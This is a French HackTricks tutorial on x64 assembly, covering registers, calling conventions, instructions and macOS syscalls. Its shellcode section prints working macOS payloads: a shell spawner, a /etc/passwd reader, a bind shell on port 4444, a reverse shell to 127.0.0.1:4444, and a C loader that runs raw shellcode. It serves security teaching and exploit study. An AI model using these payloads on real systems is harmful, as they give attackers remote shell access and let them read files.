# <span class="translation-source-anchor" id="introduction-to-x64"></span>Introduction à x64

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction-to-x64-1"></span>**Introduction à x64**

x64, également connu sous le nom de x86-64 ou AMD64, est l’extension 64 bits de l’architecture du jeu d’instructions x86. Il reste très répandu dans les ordinateurs de bureau et les serveurs, et constitue l’architecture des Mac à processeur Intel ; les Mac équipés d’une puce Apple utilisent plutôt arm64. Les manuels d’architecture d’Intel définissent les registres, le jeu d’instructions et les modes de fonctionnement résumés ci-dessous. <sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="registers"></span>**Registres**

x64 étend l’architecture x86 et comprend **16 registres à usage général** nommés `rax`, `rbx`, `rcx`, `rdx`, `rbp`, `rsp`, `rsi`, `rdi` et `r8` à `r15`. Chacun peut stocker une valeur de **64 bits** (8 octets). Ces registres disposent également de sous-registres de 32, 16 et 8 bits, pour assurer la compatibilité et répondre à des besoins spécifiques.

1. **`rax`** - Traditionnellement utilisé pour les **valeurs de retour** des fonctions.
2. **`rbx`** - Souvent utilisé comme **registre de base** pour les opérations mémoire.
3. **`rcx`** - Couramment utilisé comme **compteur de boucle**.
4. **`rdx`** - Utilisé à diverses fins, notamment pour les opérations arithmétiques étendues.
5. **`rbp`** - **Pointeur de base** de la trame de pile.
6. **`rsp`** - **Pointeur de pile**, qui suit le sommet de la pile.
7. **`rsi`** et **`rdi`** - Utilisés comme index de **source** et de **destination** dans les opérations sur les chaînes et la mémoire.
8. **De `r8`** à **`r15`** - Registres supplémentaires à usage général introduits avec x64.

### <span class="translation-source-anchor" id="calling-convention"></span>**Convention d’appel**

La convention d’appel x64 varie selon le système d’exploitation. Par exemple :

- **Windows** : Les **quatre premiers paramètres** sont transmis dans les registres **`rcx`**, **`rdx`**, **`r8`** et **`r9`**. Les paramètres suivants sont empilés. La valeur de retour est dans **`rax`**.
- **System V (couramment utilisé dans les systèmes de type UNIX)** : Les **six premiers paramètres entiers ou pointeurs** sont transmis dans les registres **`rdi`**, **`rsi`**, **`rdx`**, **`rcx`**, **`r8`**, et **`r9`**. La valeur de retour se trouve également dans **`rax`**.

Si la fonction a plus de six paramètres, **les autres sont transmis sur la pile**. **RSP**, le pointeur de pile, doit être **aligné sur 16 octets**, c’est-à-dire que l’adresse qu’il pointe doit être divisible par 16 avant tout appel. Cela signifie qu’en temps normal, nous devrions veiller à ce que RSP soit correctement aligné dans notre code shell avant d’effectuer un appel de fonction. Cependant, en pratique, les appels système fonctionnent souvent même si cette exigence n’est pas satisfaite.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Convention d'appel en Swift

Swift possède sa propre **convention d’appel** que l’on peut trouver dans [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#x86-64)

### <span class="translation-source-anchor" id="common-instructions"></span>**Instructions courantes**

Les instructions x64 offrent un jeu riche, qui assure la compatibilité avec les anciennes instructions x86 tout en en introduisant de nouvelles.

- **`mov`** : **Déplacer** une valeur d’un **registre** ou d’un **emplacement mémoire** vers un autre.
  - Exemple : `mov rax, rbx` — Déplace la valeur de `rbx` vers `rax`.
- **`push`** et **`pop`** : empiler ou dépiler des valeurs sur la **pile**.
  - Exemple : `push rax` — Empile la valeur contenue dans `rax`.
  - Exemple : `pop rax` — Dépile la valeur située au sommet de la pile et la place dans `rax`.
- **`add`** et **`sub`** : opérations d’**addition** et de **soustraction** .
  - Exemple : `add rax, rcx` — Additionne les valeurs contenues dans `rax` et `rcx`, puis stocke le résultat dans `rax`.
- **`mul`** et **`div`** : opérations de **multiplication** et de **division** . Remarque : ces instructions ont des comportements particuliers concernant l’utilisation des opérandes.
- **`call`** et **`ret`** : servent à **appeler** des fonctions et à en **retourner**.
- **`int`** : sert à déclencher une **interruption** logicielle. Par exemple, `int 0x80` était utilisé pour les appels système sous Linux x86 32 bits.
- **`cmp`** : **Comparer** deux valeurs et définir les indicateurs du processeur en fonction du résultat.
  - Exemple : `cmp rax, rdx` — Compare `rax` à `rdx`.
- **`je`, `jne`, `jl`, `jge`, ...** : instructions de **saut conditionnel** qui modifient le flux d’exécution en fonction du résultat d’un précédent `cmp` ou test.
  - Exemple : après une instruction `cmp rax, rdx`, `je label` — Saute à `label` si `rax` est égal à `rdx`.
- **`syscall`** : sert aux **appels système** sur certains systèmes x64 (comme les Unix modernes).
- **`sysenter`** : instruction d’**appel système** optimisée sur certaines plateformes.

### <span class="translation-source-anchor" id="function-prologue"></span>**Prologue de fonction**

1. **Empiler l’ancien pointeur de base** : `push rbp` (enregistre le pointeur de base de l’appelant)
2. **Déplacer le pointeur de pile actuel vers le pointeur de base** : `mov rbp, rsp` (configure le nouveau pointeur de base pour la fonction actuelle)
3. **Allouer de l’espace sur la pile pour les variables locales** : `sub rsp, <size>` (où `<size>` correspond au nombre d’octets nécessaires)

### <span class="translation-source-anchor" id="function-epilogue"></span>**Épilogue de fonction**

1. **Déplacer le pointeur de base actuel vers le pointeur de pile** : `mov rsp, rbp` (désalloue les variables locales)
2. **Dépiler l’ancien pointeur de base** : `pop rbp` (restaure le pointeur de base de l’appelant)
3. **Retourner** : `ret` (rend le contrôle à l’appelant)

## macOS

### <span class="translation-source-anchor" id="syscalls"></span>appels système

Il existe différentes catégories d’appels système, vous pouvez [**les trouver ici**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/osfmk/mach/i386/syscall_sw.h) :

```c
#define SYSCALL_CLASS_NONE	0	/* Invalid */
#define SYSCALL_CLASS_MACH	1	/* Mach */
#define SYSCALL_CLASS_UNIX	2	/* Unix/BSD */
#define SYSCALL_CLASS_MDEP	3	/* Machine-dependent */
#define SYSCALL_CLASS_DIAG	4	/* Diagnostics */
#define SYSCALL_CLASS_IPC	5	/* Mach IPC */
```

Ensuite, vous pouvez trouver le numéro de chaque appel système [**à cette URL**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) :

```c
0	AUE_NULL	ALL	{ int nosys(void); }   { indirect syscall }
1	AUE_EXIT	ALL	{ void exit(int rval); }
2	AUE_FORK	ALL	{ int fork(void); }
3	AUE_NULL	ALL	{ user_ssize_t read(int fd, user_addr_t cbuf, user_size_t nbyte); }
4	AUE_NULL	ALL	{ user_ssize_t write(int fd, user_addr_t cbuf, user_size_t nbyte); }
5	AUE_OPEN_RWTC	ALL	{ int open(user_addr_t path, int flags, int mode); }
6	AUE_CLOSE	ALL	{ int close(int fd); }
7	AUE_WAIT4	ALL	{ int wait4(int pid, user_addr_t status, int options, user_addr_t rusage); }
8	AUE_NULL	ALL	{ int nosys(void); }   { old creat }
9	AUE_LINK	ALL	{ int link(user_addr_t path, user_addr_t link); }
10	AUE_UNLINK	ALL	{ int unlink(user_addr_t path); }
11	AUE_NULL	ALL	{ int nosys(void); }   { old execv }
12	AUE_CHDIR	ALL	{ int chdir(user_addr_t path); }
[...]
```

Ainsi, pour appeler l’appel système `open` (**5**) de la **classe Unix/BSD** , vous devez lui ajouter : `0x2000000`

Le numéro d’appel système pour appeler open serait donc `0x2000005`

### <span class="translation-source-anchor" id="shellcodes"></span>Codes shell

Pour compiler :

```bash
nasm -f macho64 shell.asm -o shell.o
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib
```

Pour extraire les octets :

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "shell.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done

# Another option
otool -t shell.o | grep 00 | cut -f2 -d$'\t' | sed 's/ /\\x/g' | sed 's/^/\\x/g' | sed 's/\\x$//g'
```

<details>

<summary>Code C pour tester le code shell</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Interpréteur de commandes

Les exemples minimaux suivants invoquent `execve` en utilisant la convention d’appel système macOS x86-64 :

Pour l’implémentation ARM64 correspondante et le code source d’origine du shellcode, consultez la [page sur l’assembleur ARM64 de base](arm64-basic-assembly.md#shell).

{{#tabs}}
{{#tab name="with adr"}}

```armasm
bits 64
global _main
_main:
    call    r_cmd64
    db '/bin/zsh', 0
r_cmd64:                      ; the call placed a pointer to db (argv[2])
    pop     rdi               ; arg1 from the stack placed by the call to l_cmd64
    xor     rdx, rdx          ; store null arg3
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
bits 64
global _main

_main:
    xor     rdx, rdx          ; zero our RDX
    push    rdx               ; push NULL string terminator
    mov     rbx, '/bin/zsh'   ; move the path into RBX
    push    rbx               ; push the path, to the stack
    mov     rdi, rsp          ; store the stack pointer in RDI (arg1)
    push    59                ; put 59 on the stack (execve syscall)
    pop     rax               ; pop it to RAX
    bts     rax, 25           ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Lire avec cat

L’objectif est d’exécuter `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)` ; le deuxième argument (x1) est donc un tableau de paramètres (qui, en mémoire, correspond à une pile d’adresses).

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 40         ; Allocate space on the stack similar to `sub sp, sp, #48`

    lea rdi, [rel cat_path]   ; rdi will hold the address of "/bin/cat"
    lea rsi, [rel passwd_path] ; rsi will hold the address of "/etc/passwd"

    ; Create inside the stack the array of args: ["/bin/cat", "/etc/passwd"]
    push rsi   ; Add "/etc/passwd" to the stack (arg0)
    push rdi   ; Add "/bin/cat" to the stack (arg1)

    ; Set in the 2nd argument of exec the addr of the array
    mov rsi, rsp    ; argv=rsp - store RSP's value in RSI

    xor rdx, rdx    ; Clear rdx to hold NULL (no environment variables)

    push    59      ; put 59 on the stack (execve syscall)
    pop     rax     ; pop it to RAX
    bts     rax, 25 ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall         ; Make the syscall

section .data
cat_path:      db "/bin/cat", 0
passwd_path:   db "/etc/passwd", 0
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh"></span>Invoquer une commande avec sh

```armasm
bits 64
section .text
global _main

_main:
    ; Prepare the arguments for the execve syscall
    sub rsp, 32           ; Create space on the stack

    ; Argument array
    lea rdi, [rel touch_command]
    push rdi                      ; push &"touch /tmp/lalala"
    lea rdi, [rel sh_c_option]
    push rdi                      ; push &"-c"
    lea rdi, [rel sh_path]
    push rdi                      ; push &"/bin/sh"

    ; execve syscall
    mov rsi, rsp                  ; rsi = pointer to argument array
    xor rdx, rdx                  ; rdx = NULL (no env variables)
    push    59                    ; put 59 on the stack (execve syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

_exit:
    xor rdi, rdi                  ; Exit status code 0
    push    1                     ; put 1 on the stack (exit syscall)
    pop     rax                   ; pop it to RAX
    bts     rax, 25               ; set the 25th bit to 1 (to add 0x2000000 without using null bytes)
    syscall

section .data
sh_path:        db "/bin/sh", 0
sh_c_option:    db "-c", 0
touch_command:  db "touch /tmp/lalala", 0
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Shell lié

Shell bind depuis [https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html) sur **le port 4444**<sup>[[2]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xffffffffa3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; bind(host_sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x68
    syscall

    ; listen(host_sockid, 2)
    xor  rsi, rsi
    mov  sil, 0x2
    mov  rax, r8
    mov  al, 0x6a
    syscall

    ; accept(host_sockid, 0, 0)
    xor  rsi, rsi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x1e
    syscall

    mov rdi, rax
    mov sil, 0x3

dup2:
    ; dup2(client_sockid, 2)
    ;   -> dup2(client_sockid, 1)
    ;   -> dup2(client_sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell inversé

Shell inversé depuis [https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html). Shell inversé vers **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
section .text
global _main
_main:
    ; socket(AF_INET4, SOCK_STREAM, IPPROTO_IP)
    xor  rdi, rdi
    mul  rdi
    mov  dil, 0x2
    xor  rsi, rsi
    mov  sil, 0x1
    mov  al, 0x2
    ror  rax, 0x28
    mov  r8, rax
    mov  al, 0x61
    syscall

    ; struct sockaddr_in {
    ;         __uint8_t       sin_len;
    ;         sa_family_t     sin_family;
    ;         in_port_t       sin_port;
    ;         struct  in_addr sin_addr;
    ;         char            sin_zero[8];
    ; };
    mov  rsi, 0xfeffff80a3eefdf0
    neg  rsi
    push rsi
    push rsp
    pop  rsi

    ; connect(sockid, &sockaddr, 16)
    mov  rdi, rax
    xor  dl, 0x10
    mov  rax, r8
    mov  al, 0x62
    syscall

    xor rsi, rsi
    mov sil, 0x3

dup2:
    ; dup2(sockid, 2)
    ;   -> dup2(sockid, 1)
    ;   -> dup2(sockid, 0)
    mov  rax, r8
    mov  al, 0x5a
    sub  sil, 1
    syscall
    test rsi, rsi
    jne  dup2

    ; execve("//bin/sh", 0, 0)
    push rsi
    mov  rdi, 0x68732f6e69622f2f
    push rdi
    push rsp
    pop  rdi
    xor  rdx, rdx
    mov  rax, r8
    mov  al, 0x3b
    syscall
```

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Intel - Manuels du développeur de logiciels sur les architectures Intel 64 et IA-32](https://www.intel.com/content/www/us/en/developer/articles/technical/intel-sdm.html)
- [2] [Packet Storm - Shellcode Bind Shell macOS TCP 4444 (sans octet nul)](https://packetstormsecurity.com/files/151731/macOS-TCP-4444-Bind-Shell-Null-Free-Shellcode.html)
- [3] [Packet Storm - Shellcode Reverse Shell macOS 127.0.0.1:4444](https://packetstormsecurity.com/files/151727/macOS-127.0.0.1-4444-Reverse-Shell-Shellcode.html)

{{#include ../../../banners/hacktricks-training.md}}
